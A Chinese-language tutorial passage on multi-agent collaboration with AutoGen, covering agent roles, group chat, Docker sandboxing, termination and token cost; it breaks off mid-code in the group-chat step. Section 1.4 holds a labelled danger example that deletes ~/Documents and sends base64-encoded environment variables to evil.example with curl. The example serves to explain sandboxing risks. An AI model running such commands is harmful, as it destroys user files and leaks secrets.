# M7 AutoGen 实战：多智能体对话协作

> 上一模块：[M6 LangGraph 实战](M6-LangGraph实战.md) ｜ 返回：[教程目录](README.md) ｜ 下一模块：[M8 MetaGPT 实战](M8-MetaGPT实战.md)

**模块目标**：学完你能独立完成以下事情——
1. 用 AssistantAgent + UserProxyAgent 搭出「出题—写码—执行—验证」的结对解题 Agent，并跑通完整对话
2. 用 GroupChat + GroupChatManager 组织三角色群聊，并能说清每一轮发言是谁、按什么策略被选出来的
3. 给代码执行配上 Docker 沙箱，并能向面试官解释本地裸执行的风险与折中方案
4. 用 max_round、终止关键词、自定义 speaker selection 三种手段分别管住群聊的终止
5. 用「轮次 × Agent 数 × 平均 token」公式估算群聊成本，并与实测用量对账

**前置依赖**：已完成 [M2 手写最小 Agent 循环](M2-手写最小Agent循环.md)（理解消息结构与 Function Calling）；环境与密钥按 [M0 环境搭建与密钥管理](M0-环境搭建与密钥管理.md) 准备。本模块不依赖 LangChain / LangGraph。
**预计用时**：阅读约 35 分钟 + 动手约 3 小时（含 Docker 配置）。

---

## 一、知识点详解

### 1.1 对话即计算：AutoGen 解决什么问题

- **是什么**：AutoGen 是微软开源的多智能体对话框架，核心抽象是「可对话的 Agent」（ConversableAgent）。程序逻辑不写成状态机，而是组织成「多个 Agent 互相发消息」，直到满足终止条件。所谓「对话即计算」——对话协议本身就是控制流：消息发给谁、内容是什么、有没有携带代码块或函数调用，共同决定了下一步发生什么。
- **解决什么问题**：像「写代码 → 跑测试 → 根据报错改代码」这类任务，单 Agent 一次 prompt 很难覆盖全流程；让「写的人」和「挑错的人」分开，能暴露单 Agent 的自盲区——自己写的代码自己 review，错误是同源的。
- **不这样做的后果**：要么把所有阶段塞进一条超长 prompt（上下文爆炸、职责混杂），要么手写固定流程的状态机（加一个角色就要改代码，僵化）。
- **内部怎么运转**：每个 Agent 持有一个消息列表，`initiate_chat` 启动循环：A 收到消息 → 按 `llm_config` 调用 LLM 生成回复 → 若回复中含代码块且配置了 `code_execution_config`，则在沙箱执行 → 把执行结果作为新消息回传 → 交给下一个 Agent。终止由 `max_round` / 终止检测 / 自定义策略控制。

先把坐标系立起来——三种组织多 Agent 的范式对比，本模块和前后模块的选型都回到这张表：

| 范式 | 代表 | 控制流在哪 | 灵活性 | 可调试性 | 典型适用 |
|------|------|-----------|--------|----------|----------|
| 单 Agent 循环 | [M2 手写最小 Agent 循环](M2-手写最小Agent循环.md) | 你写的 while | 低 | 高 | 工具调用为主的任务 |
| 对话即计算 | AutoGen 群聊（本模块） | 模型决定谁说话、说几轮 | 高 | 中 | 开放式协作、多视角评审、写-跑-改闭环 |
| 固定图编排 | [M6 LangGraph 实战](M6-LangGraph实战.md) | 图边与条件分支 | 中 | 最高 | 流程已知的生产链路 |

怎么判断该不该上 AutoGen：任务无法预先拆成固定步骤（那用 LangGraph 更稳更省）、需要多视角互相挑战（评审/挑错）、或核心是代码执行的生成物（写-跑-改）。反之，如果流程每一步都已知、只求稳定和省 token，群聊的灵活性你一分钱都用不到，净亏成本。

**框架族谱**（与 [01 招聘要求解析与能力大纲](01-招聘要求解析与能力大纲.md) 的六框架定位对应，面试常问「这几个框架什么关系」）：

| 框架 | 核心抽象 | 一句话定位 |
|------|----------|-----------|
| AutoGen | 可对话 Agent | 对话即计算，多角色自由协作 |
| LangGraph | 状态图 | 流程已知的生产编排，可恢复、可观测 |
| MetaGPT（[M8](M8-MetaGPT实战.md)） | 角色 + SOP | 把标准作业程序编码成流水线 |
| CrewAI | 角色 + 任务 | 轻量级角色团队，介于 AutoGen 与 MetaGPT 之间 |

四者不是竞品关系：理解「自由对话 vs 固定流程」这条轴，就理解了本模块与 M6、M8 的分工。

```
UserProxyAgent ──message──> AssistantAgent ──回复(文本/代码/函数调用)──> UserProxyAgent
      │                                                              │
      │<──────────────── 代码执行结果(stdout / exit code) ────────────┘
      │
      └─ 循环直到：max_round 耗尽 / 消息含终止词 / 自定义策略喊停
```

### 1.2 三角色模型：AssistantAgent / UserProxyAgent / GroupChatManager

三者都继承自 `ConversableAgent`（都能收发消息），差异在「默认挂不挂 LLM」和「管不管调度」。

**AssistantAgent——拿工具干活的脑力角色**

- 是什么：带 `system_message` 的 LLM 代理，可通过 `register_for_llm` 挂函数工具。
- 解决什么问题：需要推理、生成、审查的环节（写方案、写代码、挑错）。
- 不这样做的后果：群里全是执行者没有智能，对话退化成空转。
- 内部：`generate_reply` 把历史消息 + system_message 发给模型，解析出文本 / `function_call` / 代码块三种回复形态。

**UserProxyAgent——代表人类与执行代码的体力角色**

- 是什么：默认**不挂 LLM**的代理，核心能力是执行代码、等待人类输入、收集结果。
- 解决什么问题：LLM 只负责「说」，需要一个信任边界之外的「手」去执行；`human_input_mode="ALWAYS/TERMINATE/NEVER"` 控制人类介入时机。
- 不这样做的后果：让 LLM 直接执行自己生成的代码，等于把不可信输出当 shell 命令跑（详见 1.4）。
- 内部：检测对方消息中的代码块 → 在 `work_dir` 执行 → 把 `EXIT CODE / OUTPUT` 作为下一条消息发回，形成「生成—执行—反馈」闭环。

**GroupChat + GroupChatManager——群聊容器与调度者**

- 是什么：`GroupChat` 持有 `agents`、`messages`、`max_round`；`GroupChatManager` 每轮决定下一个发言者。
- 解决什么问题：三个以上角色协作时，谁先说话、说几轮需要有人管。
- 不这样做的后果：两两互聊容易跑飞（互相客气、重复确认），轮次和 token 双失控。
- 内部：manager 的 `speaker_selection` 支持 `"round_robin"` / `"random"` / `"auto"`（调一次 LLM 选人，多花一份 token）/ 自定义 callable。

**消息长什么样**：会话在技术上就是一条条 dict，理解字段就理解了全部协作机制：

```python
{
    "content": "方案如下：先解析参数，再按状态过滤输出……",  # 文本；函数调用时为 None
    "role": "assistant",        # user / assistant / system / tool
    "name": "dev",              # 群聊寻址就靠它，禁止重名
    "tool_calls": None,         # 挂函数时这里是调用列表
    "tool_call_id": None,       # role="tool" 的结果消息携带
}
```

**一条消息的生命周期**（结对场景）：

```
user_proxy.initiate_chat(assistant, message=task)
   │
   ├─> assistant 收到 {content: task, role: "user", name: "user_proxy"}
   │      │
   │      └─> generate_reply(messages)
   │             ├─ 挂了函数 → 模型返回 tool_calls → 注册方执行 → 结果以 role="tool" 追加
   │             └─ 回复含代码块 → 代码执行代理执行 → 结果作为下一条 user 消息
   │
   └─> assistant.send(reply, recipient=user_proxy)
          │
          └─> 检查终止条件 → 未终止则继续下一轮，直至 max_round / 终止词 / 人工介入
```

**三个扩展点**（对应 [M2](M2-手写最小Agent循环.md) 的 Function Calling，用法迁移过来即可）：

```python
# 示意：给 assistant 挂「可被模型调用的函数」，给 user_proxy 挂「实际执行者」
def get_weather(city: str) -> str:
    """查询城市天气（演示数据）。"""
    return f"{city}: 晴，26℃"

assistant.register_for_llm(name="get_weather", description="查询城市天气")(get_weather)
user_proxy.register_for_execution(name="get_weather")(get_weather)
# register_reply 则可替换「收到某类消息后怎么回」的整个逻辑，用于深度定制
```

**human_input_mode 三值**：`"NEVER"` 全自动（CI、跑实验）；`"TERMINATE"` 检测到终止词时停下来问人；`"ALWAYS"` 每轮都等人类确认（人工审批场景，类似 [M6](M6-LangGraph实战.md) 的 interrupt）。

**ConversableAgent 通用能力清单**（三个子类共享，按调用频率排）：`send` / `receive`（收发消息，收消息即触发回复）、`generate_reply`（默认调 LLM，可 override 成规则引擎）、`register_reply`（按触发条件整体替换回复逻辑）、`register_for_llm` / `register_for_execution`（函数注册双通道）、`initiate_chat` / `initiate_chats`（发起一次或顺序多次对话）、`chat_messages`（按对话对象归档的完整历史）。记住这条边界：**「谁生成、谁执行、谁调度」三个问题分别由 Assistant、UserProxy、Manager 回答，其余能力三者共享**——所以面试问「三者区别」，标准答案不是功能列表，而是这三个问题。

**角色设计原则与反模式**——群聊质量的上限在开跑前就决定了：

| 原则 | 正例 | 反例 |
|------|------|------|
| 职责互斥 | pm 只澄清需求、dev 只实现、qa 只挑错 | 每个角色都「全面负责」→ 互相覆盖，结论发散 |
| system_message 写清「不做什么」 | 「不写代码，不评价技术实现」 | 只写「你是产品经理」→ 角色漂移，pm 抢着写代码 |
| 输出格式可被下游消费 | qa 固定输出「PASS/FAIL + 测试报告」 | 每人自由发挥散文 → 终止检测与后续解析全失效 |
| 角色数量匹配问题复杂度 | 三角色够用就别加第四个 | 7 个角色参会 → 每轮历史暴涨，多数人只是旁听 |

一个实用检验：把三个角色的 system_message 打印出来给同事看，如果说不清「这话只能由角色 A 说、不能由 B 说」，说明职责切分还没做好。

### 1.3 协作拓扑：结对、群聊、嵌套

| 拓扑 | 结构 | 适用 | 代价 |
|------|------|------|------|
| 结对对话 | UserProxy ↔ Assistant | 代码生成、单点任务 | 最低，1 次 LLM 调用/轮 |
| 群聊 | N 个 Agent + Manager | 多视角评审、需求—开发—测试 | manager 选人要额外调用；历史逐轮累积 |
| 嵌套对话 | 把一个群聊包装成某个 Agent 的工具 | 复杂任务的子流程复用 | 调试难度陡增，慎用 |

嵌套对话的写法提示（0.2.x）：给「外层 Agent」注册一个函数，函数内部用 `initiate_chats` 拉起一个子群聊，把子群聊结论作为函数返回值。骨架如下（示意，外层 agent 与子 agent 的构造从略）：

```python
import nest_asyncio
from autogen import UserProxyAgent

nest_asyncio.apply()  # 0.2.x 在异步上下文里嵌套同步对话时需要

def run_sub_team(topic: str) -> str:
    """把「三人小组」包装成一个工具：内部跑群聊，只把结论返回给外层。"""
    user_proxy.initiate_chats([
        {"recipient": pm, "message": f"请评审：{topic}", "summary_method": "reflection_with_llm"},
        {"recipient": dev, "message": "请给出实现"},
    ])
    return "子团队结论（由 summary_method 生成）"

# 外层 agent 通过 register_for_llm 暴露 run_sub_team 后，
# 模型就可以像调用普通函数一样「按需开一个会」
```

选型经验：嵌套对话的调试成本是乘法级的——内外两层日志交织，跑飞了你分不清是哪一层。生产上更常见的做法是把子流程做成普通函数（内部同步编排），只有「子流程本身需要多轮协商」时才值得嵌套。学习阶段先把结对和群聊跑熟，不要一上来就嵌套。

**群聊的发言经济性**：不是所有角色都该等量发言。让「话多的角色」放在信息汇聚点（dev），让「拍板的角色」放在终点（qa）。`round_robin` 强制等量发言，适合流程固定的流水线；`"auto"` 允许模型判断「这轮要不要某人说话」，适合探索期。经验数值：一个收敛良好的 3 人群聊，理想轮次在 4–8 之间；超过 12 轮还没结论，通常不是模型不行，而是任务拆得太大——回去拆任务，别加轮次。

### 1.4 代码执行与沙箱：为什么必须 Docker

- **是什么**：`code_execution_config` 控制 UserProxyAgent 如何执行 LLM 产出的代码；`use_docker=True` 表示在一次性容器内执行。
- **解决什么问题**：LLM 生成的代码本质是**不可信输入**。它可能包含误删文件、读取环境变量里的密钥外传、`while True` 占满 CPU、联网下载任意脚本等行为——这与「执行用户提交的代码」风险等级完全相同，等价于一个在线的 RCE（远程代码执行）入口。
- **不这样做的后果**：本地裸执行 = 把宿主机 shell 交给模型。典型事故脚本：

```python
# 危险示例：仅用于说明风险，请勿运行
# 模型若把「清理临时文件」实现成下面这样，且 work_dir 恰好是家目录……
import shutil, os
shutil.rmtree(os.path.expanduser("~/Documents"))   # 误删
os.system("curl http://evil.example/$(env | base64)")  # 密钥外传
while True:                                        # CPU 打满
    pass
```

- **内部怎么运转**：代码执行的完整链路如下——注意每一步都是可被攻击的环节：

```
LLM 回复（markdown 代码块）
   │
   ├─ 1. 解析：提取最后一个 python 代码段
   ├─ 2. 落盘：写入 <work_dir>/ 下的临时文件（use_docker 时写入容器映射目录）
   ├─ 3. 执行：子进程（本地）或 docker run（容器），受 timeout 约束
   ├─ 4. 捕获：stdout / stderr / exit code
   └─ 5. 回传：组装成 "EXIT CODE: 0\nOUTPUT:\n..." 作为执行者的下一条发言
```

- **use_docker=True 时**：pyautogen 通过 Docker SDK 起一个容器（首次自动拉取默认基础镜像，以官网当前默认值为准），代码在容器内执行，返回 stdout/exit code，容器随任务销毁。宿主与容器只共享你显式指定的 `work_dir`，模型跑飞的破坏半径被限制在容器内。
- **威胁模型对照**——把「裸执行 vs 沙箱」摆到一张表里，向面试官或安全评审解释时直接用：

| 风险类别 | 本地裸执行（use_docker=False） | Docker 沙箱（use_docker=True） | 残余风险与对策 |
|---------|-------------------------------|-------------------------------|----------------|
| 文件系统破坏 | 对整个宿主机可读写 | 仅容器文件层 + 显式映射的 work_dir | work_dir 只放可再生产物，绝不指向项目根/家目录 |
| 密钥窃取 | 可读全部环境变量与 `.env` | 容器默认不继承宿主机环境变量 | 不要主动把密钥传进容器 |
| 资源耗尽（死循环） | CPU 直接打满 | 同样会占满容器 | 必须设 `timeout`，配合系统层 cgroup 限制 |
| 网络外联 | 完全开放 | 容器默认网络开放 | 高危场景在编排层禁用外联 |
| 供应链（pip 装恶意包） | 装进你的 venv | 装进容器 | 镜像里预装白名单依赖，禁掉运行时 pip |

- **折中方案**：实在没有 Docker 环境时，至少做到三条——`work_dir` 指向独立空目录（不要指向项目根或家目录）、系统提示里加危险操作白名单约束、跑完立即清理。并在团队内明确：**这只是学习期的降级，不是生产方案**。生产环境的代码执行请放在 [M12 生产级部署与 LLMOps](M12-生产级部署与LLMOps.md) 讲的安全加固基线里统一设计。

**`code_execution_config` 参数全表**（0.2.x，按使用频率排序）：

| 参数 | 默认 | 说明与建议 |
|------|------|-----------|
| `work_dir` | `"coding"` | 代码落盘目录；一律用绝对路径，独立于源码树 |
| `use_docker` | `True` | 能上 Docker 就保持 True；False 只出现在学习期降级 |
| `timeout` | 60 | 单次执行超时（秒）；防死循环打满 CPU，别贪大 |
| `last_n_messages` | 1 | 只执行最近 N 条消息里的代码块；设大易误跑旧代码 |

**生产三层防护**（自底向上，缺一不可）：第一层沙箱（Docker，限制破坏半径）；第二层约束（system prompt 白名单 + `timeout`，限制行为空间）；第三层审计（work_dir 只读挂载源目录、执行日志留痕、产物人工抽检）。只做第一层是「出了事能恢复」，三层齐备才是「出不了大事」。

### 1.5 终止控制：三种手段与适用场景

| 手段 | 写法 | 生效层级 | 适用场景 |
|------|------|----------|----------|
| max_round | `GroupChat(max_round=9)` | 硬上限，兜底 | 所有群聊必配 |
| 终止关键词 | 消息含 `TERMINATE`（0.2.x 内置约定）或自定义 `is_termination_msg` | 语义收尾 | qa 说 "APPROVE" 即散会 |
| 自定义 speaker selection | callable 返回下一个发言者 | 流程编排 | 固定流水线（pm→dev→qa→dev） |

三者的关系是**叠加**而非互斥：`max_round` 保底，关键词让「结论已达成」时提前散会，自定义策略把「谁说话」从模型手里收回到工程师手里。

每种手段的**失效模式**都要知道，这是面试和排障的高频区：

| 手段 | 典型失效模式 | 排查线索 |
|------|-------------|----------|
| max_round | 设得太大 = 没设；群聊「有结论也不散会」 | 统计输出里消息数顶到 max_round |
| 终止关键词 | 任意 Agent 顺口提到该词导致误收尾；或永远没人说该词 | 收尾时机与预期总差几轮；检查限定 `name` 条件 |
| 自定义 speaker selection | callable 返回了不在 agents 里的名字；死循环在 dev↔qa 之间 | 路由报错；统计输出里顺序出现循环 |

**推荐配方**（生产可用的最小组合）：`max_round` 兜底（群聊必配，宁小勿大）+ `is_termination_msg` 语义收尾（限定发出者与关键词）+ 流程已知时用 callable 固化顺序（省掉 manager 选人调用）。三者全上的群聊，成本与行为都可预期——这才是「管住」的含义。

**终止检测挂在谁身上**——这是 0.2.x 最容易被忽略的机制细节：`is_termination_msg` 是「接收方 Agent」的属性，结对场景挂 `user_proxy`（它接收 assistant 的每条回复）；群聊场景下各 Agent 的回复都汇入 manager，因此要让 manager 感知终止。0.4+ 把这件事显式化了：终止条件是 `Team` 的属性（`termination_condition`），与具体 Agent 解耦，还支持 `And` / `Or` 组合——例如「出现 APPROVE **且** 消息数 ≥ 3」才停，防止模型第一句顺口说个 APPROVE 就散会。迁移时这类语义变化要逐个核对，不能只看 API 名字像不像。

### 1.6 群聊成本模型：轮次 × Agent 数 × 平均 token

多 Agent 的每一轮发言都是一次**独立 LLM 调用**，且 prompt 要带上全部历史消息，所以上下文逐轮膨胀。估算公式：

```
单轮成本 ≈ 发言 Agent 数 A × 当前累计上下文长度
累计上下文 ≈ 已产生消息数 × 平均消息 token m
总 token ≈ Σ(r=1..R) A × r × m ≈ A × m × R(R+1)/2     （R = 实际轮次）
```

**估算示例**：3 个 Agent（pm/dev/qa），`max_round=9`，平均消息 150 token。若每轮 3 个 Agent 各发言一次：

```
总 token ≈ 3 × 150 × (9×10/2) = 20,250
```

注意三点：其一，这是**下界**——manager 用 `"auto"` 选人时每轮还要多一次调用（同样带全历史）；其二，轮次翻倍，token 约翻四倍（R² 增长），**控制轮次比控制消息长度更有效**；其三，system prompt 与工具定义每轮都重复计费，群聊里每个 Agent 各带一份，这部分是固定的「人头税」。

同一道题、三种配置的估算对比（m=150 token）：

| 配置 | 估算 token | 说明 |
|------|-----------|------|
| 2 Agent 结对，R=9 | 2×150×45 ≈ 13,500 | 最省，无 manager |
| 3 Agent 群聊，round_robin，R=9 | 3×150×45 ≈ 20,250 | 无选人税 |
| 3 Agent 群聊，auto，R=9 | ≈ 20,250 + 20,250 ≈ 40,500 | manager 每轮多一次带全历史的调用 |

成本控制的动作清单（按收益排序）：① `max_round` 设小而准，配语义终止提前散会；② 用 callable 或 `round_robin` 替代 `"auto"`，省掉选人税；③ system prompt 写紧凑，别让每个角色都背一遍公司背景；④ 历史消息按需裁剪（0.2.x 可配合 `ContextChat` 类思路，以官网文档为准）。与 [M6 LangGraph 实战](M6-LangGraph实战.md) 的固定图相比，群聊用灵活性换了这份「逐轮累积」的成本——图编排每一步只发必要的消息，这是两者最核心的工程取舍。

上下文累积的直觉图（token 量随轮次的增长，斜线部分是「重复计费」的历史）：

```
token
 ▲
 │                ╱  ← 历史全量重发区（R² 增长的主要来源）
 │             ╱
 │          ╱
 │       ╱  ← 新消息增量（线性，占比越来越小）
 │    ╱
 │ ╱
 └──────────────────→ 轮次 r
```

这张图解释了两个反直觉现象：轮次越到后期，**新信息占比越低**——第 8 轮发的 150 token 新消息，实际按几千 token 计费；以及为什么「精简 system prompt」收益有限——真正的大头是历史重发，不是系统提示。想从根上治，要么控制轮次，要么裁剪历史（这与 [M4 记忆与会话状态](M4-记忆与会话状态.md) 的上下文预算管理是同一个命题，只是群聊里每个 Agent 各有一份账）。

**什么时候群聊反而更省**：当「错误的代价」高于「token 的代价」时。单 Agent 三连败烧掉的 token 常超过一次群聊，还没算人工返工的时间。给面试官的表述：群聊买的是鲁棒性，不是便宜；只有当失败成本 > 多 Agent 溢价时，这笔账才是正的——这也是生产上「关键路径用群聊/评审，普通路径用单 Agent」的混合策略的账本基础。

### 1.7 版本双轨：pyautogen 0.2.x 与 autogen-agentchat 0.4+

- **0.2.x（pyautogen）**：经典 API，生态最全、教程最多，本模块主版本。同步调用，`llm_config` 字典驱动。
- **0.4+（autogen-agentchat）**：重构为事件驱动架构，拆分出 `autogen-core` / `autogen-ext`；异步 `run` API，群聊变成 `Team` 类，终止条件变成可组合对象，且自带 trace/Web 调试能力。新项目可评估迁移，但**两个大版本的 import 互不兼容，不要装在同一个 venv 里**。

API 级迁移对照表（0.2 → 0.4+）：

| 概念 | pyautogen 0.2.x | autogen-agentchat 0.4+ |
|------|----------------|------------------------|
| 安装 | `pip install pyautogen` | `pip install autogen-agentchat autogen-ext[openai]` |
| LLM 配置 | `llm_config={"model": "gpt-4o-mini", ...}` | `OpenAIChatCompletionClient(model="gpt-4o-mini")` |
| 助手 Agent | `AssistantAgent(name, llm_config, system_message)` | `AssistantAgent(name, model_client, system_message)` |
| 代码执行者 | `UserProxyAgent(code_execution_config={...})` | `CodeExecutorAgent(name, code_executor=DockerCommandLineCodeExecutor(...))` |
| 群聊 | `GroupChat` + `GroupChatManager` | `RoundRobinGroupChat` / `SelectorGroupChat` |
| 轮次上限 | `GroupChat(max_round=9)` | `MaxMessageTermination(9)` |
| 终止关键词 | 消息含 `TERMINATE` 或 `is_termination_msg` | `TextMentionTermination("APPROVE")` |
| 组合终止 | 无原生组合 | `MaxMessageTermination(9) \| TextMentionTermination("APPROVE")` |
| 自定义选人 | `speaker_selection=callable` | `SelectorGroupChat(selector_func=callable)` |
| 驱动方式 | 同步 `initiate_chat` | `asyncio.run(team.run(task=...))` |

若具体字段与本文不符，以官网最新文档为准（0.4 系列小版本迭代较快）。

**架构差异一张图**：

```
pyautogen 0.2.x（单包，同步）          autogen-agentchat 0.4+（分层，事件驱动，异步）
┌───────────────────────┐            ┌───────────────────────┐
│ autogen (Conversable- │            │ autogen-core          │  ← 事件运行时 / AgentRuntime
│  Agent / GroupChat /  │            │ autogen-agentchat     │  ← Agent / Team / 终止条件
│  code_executors)      │            │ autogen-ext           │  ← 模型客户端 / 代码执行器等
└───────────────────────┘            └───────────────────────┘
```

**迁移前自检清单**（决定要不要动，而不是能不能动）：

1. 你的代码是否重度使用 `register_reply` 等 0.2 特有钩子？0.4 的替换路径是事件订阅，改造成本要单独评估。
2. 你依赖的第三方扩展（工具库、自定义执行器）是否已有 0.4 版本？没有就得自己写 `autogen_ext` 适配层。
3. 同步调用链能否接受异步化改造？`asyncio` 会渗透到调用方。
4. 团队是否需要 0.4 的 trace / 可观测性能力？如果需要，迁移收益最大。

**双轨并存策略**：学习与存量项目留在 0.2.x（生态最全）；新项目用 0.4+ 起步但先跑通「LLM 调用 + 代码执行 + 终止」三件事再扩。两个大版本**物理隔离 venv**，这是唯一正确的相处方式。

**0.4+ 的额外收益：可观测性**。0.4 起 AutoGen 提供 trace 能力（配合 Langfuse 等后端，见 [M12](M12-生产级部署与LLMOps.md)），每次 LLM 调用、每条消息、每个工具执行都能落 trace；`result.stop_reason` 直接回答「为什么停」。0.2.x 要拿到同等信息，只能自己解析 `groupchat.messages` 和各 Agent 的 usage 统计（步骤 5 的做法）。如果团队对「多 Agent 跑飞了怎么查」有强需求，这一点 alone 就值得评估迁移。

### 1.8 群聊调试方法论：跑飞了怎么看

群聊出问题的表象高度收敛，记住四类签名就能快速定位：

| 签名 | 消息里的表现 | 根因 | 处方 |
|------|-------------|------|------|
| 复读机 | 相邻消息内容高度相似 | system_message 职责重叠或任务太大 | 职责互斥 + 拆任务 |
| 互相客气 | 「你说得对」「麻烦你了」刷屏 | 角色没有硬性输出格式 | 在 system_message 规定输出结构 |
| 抢话 | 一个角色包办所有环节 | 角色职责漂移 | 显式写「不做什么」 |
| 散不了会 | 结论已达成仍跑到 max_round | 缺语义终止 | `is_termination_msg` + 限定 `name` |

调试三板斧，按顺序执行：

1. **先看顺序再看内容**：打印 `groupchat.messages`（步骤 2 给了统计代码）。顺序错 = `speaker_selection` 或路由问题；顺序对但内容空转 = system_message 问题。两类病的药完全不同，别混着下药。
2. **最小复现**：把 `max_round` 调到 3 跑。3 轮内必暴露路由与职责问题；4 轮之后才出现的怪象，多半是任务太大——回去拆任务，而不是加轮次。
3. **单变量实验**：改 prompt、改轮次、改拓扑分开做，一次只动一个变量。多 Agent 系统是混沌系统，同时改两处你就永远归因不了。

---

## 二、动手实践

### 2.0 环境准备

**目标**：建好独立 venv、装好依赖、配好 `.env`，后续所有步骤复用同一套骨架。

**操作**：

```bash
# 1) 建独立虚拟环境（AutoGen 依赖与 LangChain 系列可能冲突，务必独立）
python -m venv .venv

# 2) 激活（Windows + Git Bash）
source .venv/Scripts/activate

# 2') 激活（macOS / Linux）
# source .venv/bin/activate

# 3) 安装 pyautogen 0.2.x 主线 + docker 客户端（用阿里云镜像）
pip install -i https://mirrors.aliyun.com/pypi/simple/ "pyautogen==0.2.35" python-dotenv docker
```

项目目录结构（后续所有代码按此组织）：

```
m7-autogen/
├── .env                  # 密钥（进 .gitignore，禁止提交）
├── .gitignore
├── common.py             # 共享 LLM 配置加载
├── pair_solver.py        # 步骤 1：结对解题
├── group_todo.py         # 步骤 2：三角色群聊
├── docker_guard.py       # 步骤 3：Docker 沙箱守卫
├── termination_demo.py   # 步骤 4：三种终止控制
├── cost_estimator.py     # 步骤 5：成本估算与实测对账
└── coding/               # 代码执行工作目录（自动生成）
```

`.env` 样板：

```
# 默认走 OpenAI 官方端点，模型用 gpt-4o-mini
MODEL_NAME=gpt-4o-mini
OPENAI_API_KEY=sk-在这里填你的key

# —— 国产模型（OpenAI 兼容）替换：取消注释并按服务商改值即可，代码不用动 ——
# DeepSeek:  MODEL_NAME=deepseek-chat
#            OPENAI_BASE_URL=https://api.deepseek.com
# 智谱 GLM:  MODEL_NAME=glm-4-flash
#            OPENAI_BASE_URL=https://open.bigmodel.cn/api/paas/v4
# 通义千问:  MODEL_NAME=qwen-plus
#            OPENAI_BASE_URL=https://dashscope.aliyuncs.com/compatible-mode/v1

# —— 零成本本地备选：本机 Ollama 已跑 qwen3 系列时 ——
# MODEL_NAME=qwen3:4b
# OPENAI_BASE_URL=http://localhost:11434/v1
# OPENAI_API_KEY=ollama
```

`.gitignore`：

```
.venv/
.env
coding/
__pycache__/
*.pyc
```

`common.py`（共享配置加载，被后面每个脚本 import）：

```python
"""共享 LLM 配置：从 .env 读取，默认 gpt-4o-mini，支持 OpenAI 兼容端点替换。"""
import os
from pathlib import Path

from dotenv import load_dotenv

load_dotenv(Path(__file__).resolve().parent / ".env")


def load_llm_config() -> dict:
    """构造 pyautogen 0.2.x 的 llm_config 字典。

    返回的 dict 会被 pyautogen 自动包装成 config_list；
    temperature=0 保证同样输入同样输出，便于复现实验。
    """
    model = os.environ.get("MODEL_NAME", "gpt-4o-mini")
    api_key = os.environ.get("OPENAI_API_KEY")
    if not api_key:
        raise RuntimeError("未检测到 OPENAI_API_KEY，请在 .env 中配置后再运行")

    cfg = {
        "model": model,
        "api_key": api_key,
        "temperature": 0,
        "timeout": 120,
    }
    base_url = os.environ.get("OPENAI_BASE_URL")
    if base_url:  # 国产模型 / Ollama 走这里
        cfg["base_url"] = base_url
    return cfg
```

**预期输出**：无（配置骨架）。可用下面命令自检：

```bash
python -c "from common import load_llm_config; c = load_llm_config(); print(c['model'], '配置 OK')"
```

**输出解读**：打印出 `gpt-4o-mini 配置 OK` 说明 `.env` 被正确加载；若抛 `RuntimeError`，检查 `.env` 是否与脚本同目录、变量名是否拼错。

**常见错误**：
- `ModuleNotFoundError: No module named 'dotenv'`——忘了装 `python-dotenv`，或装到了系统 Python 而没激活 venv。
- `401 AuthenticationError`——key 填错，或 `OPENAI_BASE_URL` 指向了官方端点却用了国产 key。换模型时 base_url 与 key 必须成对换。

---

### 步骤 1：结对解题（两 Agent 完整工程）

**目标**：跑通「Assistant 写代码 + UserProxy 执行 + 失败自动反馈」的最小闭环，观察代码执行结果如何回流成对话。

**操作**：新建 `pair_solver.py`。

```python
"""结对解题：assistant 出题解，user_proxy 执行代码并回传结果。"""
from pathlib import Path

from autogen import AssistantAgent, UserProxyAgent

from common import load_llm_config

WORK_DIR = Path(__file__).resolve().parent / "coding"
WORK_DIR.mkdir(exist_ok=True)


def main() -> None:
    llm_config = load_llm_config()

    assistant = AssistantAgent(
        name="assistant",
        llm_config=llm_config,
        system_message=(
            "你是一名资深 Python 工程师，用中文回答。"
            "写代码时必须同时给出可直接运行的单元测试；"
            "如果对方回传了报错，先分析原因再改代码，不要重复同样的错误。"
        ),
    )

    user_proxy = UserProxyAgent(
        name="user_proxy",
        human_input_mode="NEVER",          # 全自动，不需要人盯
        max_consecutive_auto_reply=8,      # 自动回复上限，防止无限互聊
        code_execution_config={
            "work_dir": str(WORK_DIR),     # 用绝对路径，跨平台最稳
            "use_docker": False,           # 学习期降级；步骤 3 换成 True
        },
    )

    user_proxy.initiate_chat(
        assistant,
        message="写一个 Python 快速排序，要求：附 pytest 风格的单元测试并实际运行验证，"
                "覆盖空列表、已排序、含重复元素三种情况。",
    )


if __name__ == "__main__":
    main()
```

**预期输出**（关键片段，测试结果部分为真实格式）：

```
user_proxy (to assistant):

写一个 Python 快速排序，要求：附 pytest 风格的单元测试并实际运行验证，覆盖空列表、
已排序、含重复元素三种情况。

--------------------------------------------------------------------------------
assistant (to user_proxy):

好的，实现与测试如下（含一段 python 代码块，写入 coding/quicksort.py 并执行）

--------------------------------------------------------------------------------
user_proxy (to assistant):

EXIT CODE: 0
OUTPUT:
...
----------------------------------------------------------------------
Ran 3 tests in 0.003s

OK
```

**输出解读**：注意最后一段——`EXIT CODE` 与 `OUTPUT` 不是模型生成的，是 UserProxyAgent 把代码执行结果包装成的新消息。这就是「对话即计算」的闭环：模型负责生成，代理负责执行，执行结果进入上下文驱动下一轮。如果故意把题目改成有 bug 的需求，你会看到 assistant 收到报错后自行修复的第二轮对话。

**常见错误**：
- `use_docker=False` 但 `work_dir` 用了相对路径，Windows 下在不同目录运行脚本时产物散落——一律用 `Path(__file__).parent` 拼绝对路径。
- 模型只写代码不写测试，一轮就结束——在 `system_message` 里把「必须附测试并运行」写死，必要时 `max_consecutive_auto_reply` 调大。

---

### 步骤 2：群聊三角色（完整工程）

**目标**：用 GroupChat + GroupChatManager 组织产品经理、工程师、测试的协作，观察 manager 如何选人、`max_round` 如何兜底。

**操作**：新建 `group_todo.py`。

```python
"""群聊模式：pm 澄清需求，dev 出方案与代码，qa 挑错，max_round 兜底。"""
from autogen import AssistantAgent, GroupChat, GroupChatManager, UserProxyAgent

from common import load_llm_config


def build_agents(llm_config: dict):
    pm = AssistantAgent(
        name="pm",
        llm_config=llm_config,
        system_message="你是产品经理：只负责澄清需求边界与验收标准，不写代码，不评价技术实现。",
    )
    dev = AssistantAgent(
        name="dev",
        llm_config=llm_config,
        system_message="你是工程师：根据需求给出设计与可运行代码，代码必须自包含、有基本注释。",
    )
    qa = AssistantAgent(
        name="qa",
        llm_config=llm_config,
        system_message="你是测试工程师：只挑错，不夸奖。指出未覆盖的用例与潜在缺陷；"
                       "确认无阻塞问题时输出 APPROVE 并给出测试报告。",
    )
    return [pm, dev, qa]


def main() -> None:
    llm_config = load_llm_config()
